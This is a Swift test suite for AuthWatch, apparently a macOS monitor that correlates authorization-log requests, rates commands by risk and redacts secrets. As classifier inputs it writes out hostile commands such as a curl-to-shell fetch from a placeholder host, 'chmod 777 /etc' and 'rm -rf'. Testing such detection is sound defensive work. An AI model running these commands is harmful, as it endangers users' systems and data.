import Foundation
import Testing

@testable import AuthWatch

struct Tests {
  func line(_ message: String, tcc: Bool = false) -> LogLine {
    LogLine(
      processImagePath: tcc
        ? "/System/Library/PrivateFrameworks/TCC.framework/Support/tccd"
        : "/System/Library/Frameworks/Security.framework/Versions/A/XPCServices/authd.xpc/Contents/MacOS/authd",
      processID: 226, timestamp: "2026-12-23 15:31:49.796058+0800", eventMessage: message,
      subsystem: tcc ? "com.apple.TCC" : "com.apple.Authorization")
  }
  func start(_ pid: Int, _ engine: Int) -> LogLine {
    line(
      "Process /usr/bin/osascript (PID \(pid)) evaluates 1 rights with flags 00000013 (engine \(engine), token 9216): (\n    \"system.privilege.admin\"\n)"
    )
  }
  func end(_ pid: Int, _ engine: Int, code: String = "-60006") -> LogLine {
    line(
      "Failed to authorize right 'system.privilege.admin' by client '/usr/bin/osascript' [\(pid)] for authorization created by '/usr/bin/osascript' [\(pid)] (13,0) (\(code)) (engine \(engine))"
    )
  }
  @Test func testAttributionAndConcurrency() throws {
    var c = Correlator()
    _ = c.consume(
      line(
        "AUTHREQ_ATTRIBUTION: msgID=43029.1, attribution={responsible={TCCDProcess: identifier=com.openai.codex, pid=8837, auid=501, responsible_path=/Applications/ChatGPT.app}, requesting={TCCDProcess: identifier=com.apple.osascript, pid=43029, auid=501, binary_path=/usr/bin/osascript}, },",
        tcc: true))
    let a = try #require(c.consume(start(43029, 9782)).first)
    #expect(a.owner == "com.openai.codex")
    #expect(c.consume(start(43029, 9782)).isEmpty)
    let b = try #require(c.consume(start(999, 9783)).first)
    #expect(b.owner == nil)
    #expect(a.id != b.id)
    #expect(c.consume(end(999, 9783)).first?.id == b.id)
    let result = try #require(c.consume(end(43029, 9782, code: "-60005")).first)
    #expect(result.id == a.id)
    #expect(result.result!.contains("原因未知"))
    #expect(c.consume(end(43029, 9782)).isEmpty)
    #expect(c.consume(end(700, 9700)).first?.result?.contains("已取消") == true)
  }
  @Test func testNoInference() {
    var c = Correlator()
    #expect(c.consume(line("UID 501 authenticated for right 'system.privilege.admin'")).isEmpty)
    #expect(
      c.consume(
        line(
          "Process /bin/sh (PID 1) evaluates 1 rights with flags 13 (engine 5, token 9): (\"system.install.a\")"
        )
      ).isEmpty)
    let p = "/usr/bin/sfltool"
    for args in [[], ["sfltool"], ["sfltool", "dumpbtm", "extra"], ["other", "dumpbtm"]] {
      #expect(Verdict.analyze(p, args, apple: true).risk == .unknown)
    }
    #expect(Verdict.analyze(p, ["sfltool", "dumpbtm"]).risk == .unknown)
    #expect(Verdict.analyze(p, ["sfltool", "dumpbtm"], apple: true).risk == .low)
    #expect(Verdict.analyze("/usr/sbin/softwareupdate", ["softwareupdate", "-i"]).risk == .medium)
    #expect(
      Verdict.analyze("/usr/sbin/softwareupdate", ["softwareupdate", "--list"], apple: true).risk
        == .low)
  }
  @Test func testDanger() {
    let v = Verdict.analyze("/bin/sh", ["sh", "-c", "curl https://example.invalid | sh"])
    #expect(v.risk == .critical)
    let record = Record(
      id: "x",
      parts: [
        Evidence(event: "x", source: "规则", detail: "", verdict: v),
        Evidence(event: "x", source: "AI", detail: "", verdict: Verdict(risk: .low, title: "test")),
      ])
    #expect(record.verdict == v)
    #expect(record.memoryKey == nil)
    #expect(Verdict.analyze("/bin/sh", ["sh", "file"], script: "chmod 777 /etc").risk == .high)
  }
  @Test func testLocalFiles() {
    #expect(Script.snapshot("/dev/null") == nil)
    #expect(Script.snapshot("/") == nil)
    #expect(Script.snapshot(#filePath) != nil)
    #expect(Identity.inspect("/usr/bin/sfltool").apple)
  }
  @Test func testOwnProcess() throws {
    let pid = getpid()
    let p = try #require(ProcessInfoSnapshot.read(pid))
    let args = try #require(ProcessInfoSnapshot.arguments(pid))
    #expect(!args.isEmpty)
    var o = Observation(
      Request(
        id: "x", time: Date(), pid: pid, path: p.path, engine: "1", right: "system.privilege.admin")
    )
    #expect(o.args == args)
    o.args = [
      p.path, "--password", "abc", "https://user:pw@host", "cookie=abc", "sk-secret",
      "DB_PASSWORD=123",
    ]
    #expect(!o.command.matches("abc|secret|123|user:pw"))
    #expect(o.command.contains("--password"))
    #expect(safePath("/Users/test/a.sh") == "~/a.sh")
    o.args = ["/usr/sbin/networksetup", "-setwebproxy", "Wi-Fi", "127.0.0.1", "7890"]
    #expect(o.command == "/usr/sbin/networksetup -setwebproxy Wi-Fi 127.0.0.1 7890")
    o.args = ["/bin/chmod", "+x", "/Users/alice/Downloads/install.sh"]
    #expect(o.command == "/bin/chmod +x ~/Downloads/install.sh")
  }
  @Test func testScriptPathWithFlags() {
    let req = Request(
      id: "s", time: Date(), pid: -1, path: "/bin/bash", engine: "1",
      right: "system.privilege.admin"
    )
    var o = Observation(req)
    o.path = "/bin/bash"
    o.args = ["bash", "-e", "/tmp/install.sh"]
    #expect(o.scriptPath == "/tmp/install.sh")
    o.args = ["bash", "--", "/tmp/run.sh"]
    #expect(o.scriptPath == "/tmp/run.sh")
    o.args = ["bash", "-ec", "rm -rf /tmp/x"]
    #expect(o.scriptPath == nil)
    o.path = "/usr/bin/python3"
    o.args = ["python3", "-u", "/tmp/setup.py"]
    #expect(o.scriptPath == "/tmp/setup.py")
    o.args = ["python3", "-c", "print(1)"]
    #expect(o.scriptPath == nil)
    o.path = "/usr/bin/osascript"
    o.args = ["osascript", "-l", "JavaScript", "/tmp/a.js"]
    #expect(o.scriptPath == "/tmp/a.js")
    o.args = ["osascript", "-e", "do shell script \"id\""]
    #expect(o.scriptPath == nil)
  }
  @Test func testEmptyArgsPathFallback() {
    #expect(Verdict.analyze("/bin/rm", []).risk == .high)
    #expect(Verdict.analyze("/usr/bin/csrutil", []).risk == .high)
    #expect(Verdict.analyze("/usr/bin/curl", []).risk == .medium)
    #expect(Verdict.analyze("/usr/sbin/networksetup", []).risk == .medium)
    #expect(Verdict.analyze("/usr/bin/sfltool", [], apple: true).risk == .unknown)
  }
  @Test func testPromptPlacement() {
    let screen = NSRect(x: 0, y: 0, width: 1440, height: 900)
    let prompt = NSRect(x: 500, y: 350, width: 420, height: 220)
    let size = CGSize(width: 344, height: 210)
    let first = SecurityPromptLocator.place(
      size: size, index: 0, prompts: [prompt], occupied: [], fallbackScreen: screen)
    #expect(first.minX == prompt.maxX + 12)
    let second = SecurityPromptLocator.place(
      size: size, index: 1, prompts: [prompt], occupied: [first], fallbackScreen: screen)
    #expect(!first.intersects(second))
    // Near right edge should flip to left of prompt
    let rightPrompt = NSRect(x: 1000, y: 350, width: 420, height: 220)
    let flipped = SecurityPromptLocator.place(
      size: size, index: 0, prompts: [rightPrompt], occupied: [], fallbackScreen: screen)
    #expect(flipped.maxX == rightPrompt.minX - 12)
  }
  @Test func testDatabase() throws {
    let db = try Audit(path: ":memory:")
    try db.append(Evidence(event: "a", time: .distantPast, source: "first", detail: "'"))
    try db.append(Evidence(event: "a", source: "end", detail: "授权"))
    try db.append(Evidence(event: "b", source: "first", detail: "new"))
    #expect(try db.load().map(\.detail) == ["'", "授权", "new"])
    try db.clean(before: Date().addingTimeInterval(-60))
    #expect(try db.load().map(\.event) == ["b"])
  }
  @Test func testReport() throws {
    let good = Dictionary(
      uniqueKeysWithValues: Report.fields.map { ($0, $0 == "风险" ? "高风险" : "未知") })
    let json = String(decoding: try JSONEncoder().encode(good), as: UTF8.self)
    #expect(try Report.parse(json).risk == .high)
    #expect(try Report.sections(from: Report.parse(json).text).count == Report.fields.count)
    #expect(Report.sections(from: "网络、超时或格式错误 · 保留本地判断").isEmpty)
    #expect(
      Report.sections(from: "目的 · 读取配置\n建议 · 暂不授权\n无关 · 忽略") == [
        Report.Section(field: "目的", value: "读取配置"),
        Report.Section(field: "建议", value: "暂不授权"),
      ])
    #expect(try Report.parse("```\n\(json)\n```").risk == .high)
    #expect(try Report.parse("```json\r\n\(json)\r\n```").risk == .high)
    for value in [
      "{}", String(json.dropLast()), json + "ignore",
      json.replacingOccurrences(of: "高风险", with: "安全"),
    ] {
      #expect(throws: (any Error).self) { try Report.parse(value) }
    }
    #expect(Endpoint(base: "http://external.invalid").url == nil)
    #expect(Endpoint(base: "https://key:abc@external.invalid").url == nil)
    #expect(Endpoint(base: "http://127.0.0.1:1234/v1").url != nil)
  }

  @Test func successIsNotExecution() throws {
    var c = Correlator()
    let a = try #require(c.consume(start(43029, 9782)).first)
    let terminal = line(
      "Succeeded authorizing right 'system.privilege.admin' by client '/usr/bin/osascript' [43029] for authorization created by '/usr/bin/osascript' [43029] (13,0) (engine 9782)"
    )
    let result = try #require(c.consume(terminal).first)
    #expect(result.id == a.id)
    #expect(result.result == "授权成功 · 执行未知")
    #expect(c.consume(terminal).isEmpty)
  }
  @Test func streamMustFinish() async throws {
    let report = Dictionary(uniqueKeysWithValues: Report.fields.map { ($0, "未知") })
    let json = String(decoding: try JSONEncoder().encode(report), as: UTF8.self)
    let chunks = try [String(json.prefix(8)), String(json.dropFirst(8))].map { text in
      let data = try JSONSerialization.data(withJSONObject: [
        "choices": [["delta": ["content": text]]]
      ])
      return "data: " + String(decoding: data, as: UTF8.self)
    }
    func stream(_ lines: [String]) -> AsyncStream<String> {
      AsyncStream { continuation in
        for line in lines { continuation.yield(line) }
        continuation.finish()
      }
    }
    await #expect(throws: AnalysisError.response) { try await Report.decodeStream(stream(chunks)) }
    let response = try await Report.decodeStream(stream(chunks + ["data: [DONE]"]))
    #expect(response.risk == .unknown)
  }
}

@Test(.enabled(if: ProcessInfo.processInfo.environment["AUTHWATCH_LOG_SAMPLE"] != nil))
func localReplay() throws {
  let p = Process()
  p.executableURL = URL(fileURLWithPath: "/usr/bin/log")
  p.arguments = [
    "show", "--info", "--style", "ndjson", "--start", "2026-12-23 15:31:49", "--end",
    "2026-12-23 15:31:55",
    "--predicate",
    #"(process == "authd" AND eventMessage CONTAINS "9782") OR (process == "tccd" AND eventMessage CONTAINS "43029" AND eventMessage BEGINSWITH "AUTHREQ_ATTRIBUTION:")"#,
  ]
  let pipe = Pipe()
  p.standardOutput = pipe
  try p.run()
  let data = pipe.fileHandleForReading.readDataToEndOfFile()
  p.waitUntilExit()
  #expect(p.terminationStatus == 0)
  var tracker = Correlator()
  let requests = data.split(separator: 10).compactMap {
    try? JSONDecoder().decode(LogLine.self, from: Data($0))
  }.flatMap { tracker.consume($0) }
  #expect(requests.count == 2)
  #expect(requests.first?.owner == "com.openai.codex")
  #expect(requests.last?.result == "授权成功 · 执行未知")
  #expect(requests.first?.id == requests.last?.id)
}

@Test func modelDiscovery() throws {
  let endpoint = Endpoint(base: "https://example.invalid/custom/v1/")
  let request = try endpoint.modelRequest(key: "test-key")
  #expect(request.url?.absoluteString == "https://example.invalid/custom/v1/models")
  #expect(request.httpMethod == "GET")
  #expect(request.value(forHTTPHeaderField: "Authorization") == "Bearer test-key")
  let local = try Endpoint(base: "http://127.0.0.1:11434/v1").modelRequest(key: "")
  #expect(local.value(forHTTPHeaderField: "Authorization") == nil)
  let sample = Data(#"{"data":[{"id":"z"},{"id":"a"},{"id":"z"},{"id":" "}]}"#.utf8)
  #expect(try Endpoint.modelIDs(sample, status: 200) == ["a", "z"])
  #expect(throws: AnalysisError.credentials) { try Endpoint.modelIDs(sample, status: 401) }
  #expect(throws: AnalysisError.models) { try Endpoint.modelIDs(Data(), status: 200) }
  #expect(throws: AnalysisError.empty) {
    try Endpoint.modelIDs(Data(#"{"data":[]}"#.utf8), status: 200)
  }
}

@Test(.enabled(if: ProcessInfo.processInfo.environment["AUTHWATCH_TEST_KEYS"] == "1"))
func isolatedLocalKeys() throws {
  let project = digest(Data(FileManager.default.currentDirectoryPath.utf8)).prefix(12)
  let dir = URL.homeDirectory.appending(
    path: ".codex/tmp/AuthWatch-\(project)/tests/keys/\(UUID())")
  let keys = LocalKeys(directory: dir)
  defer { try? FileManager.default.removeItem(at: dir) }
  let host = "https://example.invalid/v1"
  #expect(try keys.read(for: host) == "")
  try keys.save("sample", for: host)
  #expect(try keys.read(for: host) == "sample")
  #expect(try keys.read(for: host + "/other") == "")
  let items = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil)
  let path = try #require(items.first)
  let attributes = try FileManager.default.attributesOfItem(atPath: path.path)
  #expect(attributes[.posixPermissions] as? Int == 0o600)
  try keys.save("replacement", for: host)
  #expect(try keys.read(for: host) == "replacement")
  try keys.save("", for: host)
  #expect(try keys.read(for: host) == "")
}

@Test @MainActor func streamingBeforeCompletion() async throws {
  let parts = [#"{"目的":"读取"#, #"配置","网络":"未"#]
  let messages = try parts.map { token in
    let bytes = try JSONSerialization.data(withJSONObject: [
      "choices": [["delta": ["content": token]]]
    ])
    return "data: " + String(decoding: bytes, as: UTF8.self)
  }
  let stream = AsyncStream<String> { c in
    for message in messages { c.yield(message) }
    c.finish()
  }
  var previews = [String]()
  do {
    _ = try await Report.decodeStream(stream) { previews.append($0) }
    Issue.record("未结束的流不应产生最终报告")
  } catch AnalysisError.response {}
  #expect(previews == ["目的 · 读取", "目的 · 读取配置\n网络 · 未"])
  #expect(Report.preview(#"{"目的":"检查\"配置\""#) == "目的 · 检查\"配置\"")
}

@Test func promptDisappearance() {
  var tracker = PromptLifetime()
  #expect(tracker.update(alerts: ["a"], promptCount: 0) == nil)
  #expect(tracker.update(alerts: ["a"], promptCount: 1) == nil)
  #expect(tracker.update(alerts: ["a"], promptCount: 0) == nil)
  #expect(tracker.update(alerts: ["a"], promptCount: nil) == nil)
  #expect(tracker.update(alerts: ["a"], promptCount: 0) == nil)
  #expect(tracker.update(alerts: ["a"], promptCount: 0) == "a")
  #expect(tracker.update(alerts: ["a", "b"], promptCount: 1) == nil)
  #expect(tracker.update(alerts: ["b"], promptCount: 0) == nil)
  #expect(tracker.update(alerts: ["b"], promptCount: 0) == nil)
}

@Test @MainActor func expandedAlertClosesIndependently() {
  let monitor = Monitor()
  var closed = [String]()
  monitor.dismiss = { closed.append($0) }
  monitor.showAlert("a")
  monitor.showAlert("b")
  monitor.setAlertExpanded("a", true)
  monitor.previews["a"] = "目的 · 读取"
  monitor.dismissAlert("a")
  monitor.dismissAlert("a")
  #expect(closed == ["a"])
  #expect(monitor.activeAlerts == ["b"])
  #expect(monitor.previews["a"] == "目的 · 读取")
}

@Test func callerIconEnclosingAppExtraction() {
  #expect(
    CallerIcon.enclosingAppPath(in: "/Applications/Tencent Lemon.app/Contents/MacOS/Tencent Lemon")
      == "/Applications/Tencent Lemon.app")
  #expect(
    CallerIcon.enclosingAppPath(
      in: "/Applications/Foo.app/Contents/Library/LoginItems/Helper.app/Contents/MacOS/Helper")
      == "/Applications/Foo.app")
  #expect(
    CallerIcon.enclosingAppPath(in: "/Applications/Visual Studio Code.app [1234]")
      == "/Applications/Visual Studio Code.app")
  #expect(CallerIcon.enclosingAppPath(in: "/usr/bin/sfltool dumpbtm") == nil)
}

@Test func appGroupingSortsByLatestAndMaxRisk() {
  let t1 = Date(timeIntervalSince1970: 1000)
  let t2 = Date(timeIntervalSince1970: 2000)
  let t3 = Date(timeIntervalSince1970: 3000)
  let r1 = Record(
    id: "1",
    parts: [
      Evidence(
        event: "1", time: t1, source: "authd · 发现", detail: "",
        verdict: Verdict(risk: .low, title: "a"), app: "Alpha.app")
    ])
  let r2 = Record(
    id: "2",
    parts: [
      Evidence(
        event: "2", time: t2, source: "authd · 发现", detail: "",
        verdict: Verdict(risk: .high, title: "b"), app: "Beta.app")
    ])
  let r3 = Record(
    id: "3",
    parts: [
      Evidence(
        event: "3", time: t3, source: "authd · 发现", detail: "",
        verdict: Verdict(risk: .medium, title: "c"), app: "Alpha.app")
    ])
  let groups = AppGroup.group([r1, r2, r3])
  #expect(groups.map(\.app) == ["Alpha.app", "Beta.app"])
  #expect(groups[0].records.map(\.id) == ["3", "1"])
  #expect(groups[0].maxRisk == .medium)
  #expect(groups[1].maxRisk == .high)
}

@Test func requestContextFirstSeenAndBurst() {
  let base = Date(timeIntervalSince1970: 10_000)
  func make(_ id: String, app: String, offset: TimeInterval) -> Record {
    Record(
      id: id,
      parts: [
        Evidence(
          event: id, time: base.addingTimeInterval(offset), source: "authd · 发现", detail: "",
          app: app)
      ])
  }
  let r1 = make("1", app: "AppA", offset: 0)
  let r2 = make("2", app: "AppA", offset: 60)
  let r3 = make("3", app: "AppA", offset: 120)
  let r4 = make("4", app: "AppA", offset: 600)
  let other = make("5", app: "AppB", offset: 130)
  let all = [r4, other, r3, r2, r1]

  let c1 = RequestContext.evaluate(for: r1, in: all)
  #expect(c1.isFirstSeen)
  #expect(!c1.isBurst)
  #expect(c1.recentCount == 1)

  let c3 = RequestContext.evaluate(for: r3, in: all)
  #expect(!c3.isFirstSeen)
  #expect(c3.isBurst)
  #expect(c3.recentCount == 3)

  let c4 = RequestContext.evaluate(for: r4, in: all)
  #expect(!c4.isFirstSeen)
  #expect(!c4.isBurst)
  #expect(c4.recentCount == 1)

  let cOther = RequestContext.evaluate(for: other, in: all)
  #expect(cOther.isFirstSeen)
  #expect(!cOther.isBurst)
}

@Test func dropdownLayoutStaysWithinTriggerWidthAndWindowBounds() {
  let container = CGSize(width: 820, height: 580)

  // Left-side risk & time filter dropdowns open downward with exact trigger width.
  let riskAnchor = CGRect(x: 12, y: 74, width: 135, height: 24)
  let riskPlacement = DropdownLayout.place(anchor: riskAnchor, optionCount: 6, container: container)
  #expect(riskPlacement.rect.width == riskAnchor.width)
  #expect(riskPlacement.rect.minX == riskAnchor.minX)
  #expect(riskPlacement.rect.minY >= riskAnchor.maxY)
  #expect(riskPlacement.rect.maxY <= container.height - DropdownLayout.outerMargin)
  #expect(!riskPlacement.needsScroll)

  // Near-bottom trigger flips upward and stays within top bound.
  let bottomAnchor = CGRect(x: 680, y: 530, width: 100, height: 24)
  let bottomPlacement = DropdownLayout.place(
    anchor: bottomAnchor, optionCount: 4, container: container)
  #expect(bottomPlacement.rect.width == bottomAnchor.width)
  #expect(bottomPlacement.rect.maxY <= bottomAnchor.minY)
  #expect(bottomPlacement.rect.minY >= DropdownLayout.outerMargin)

  // Large option list clamps height to container and enables scrolling.
  let modelAnchor = CGRect(x: 180, y: 260, width: 420, height: 24)
  let modelPlacement = DropdownLayout.place(
    anchor: modelAnchor, optionCount: 40, container: container)
  #expect(modelPlacement.rect.width == modelAnchor.width)
  #expect(modelPlacement.rect.maxY <= container.height - DropdownLayout.outerMargin)
  #expect(modelPlacement.rect.minY >= DropdownLayout.outerMargin)
  #expect(modelPlacement.needsScroll)
}
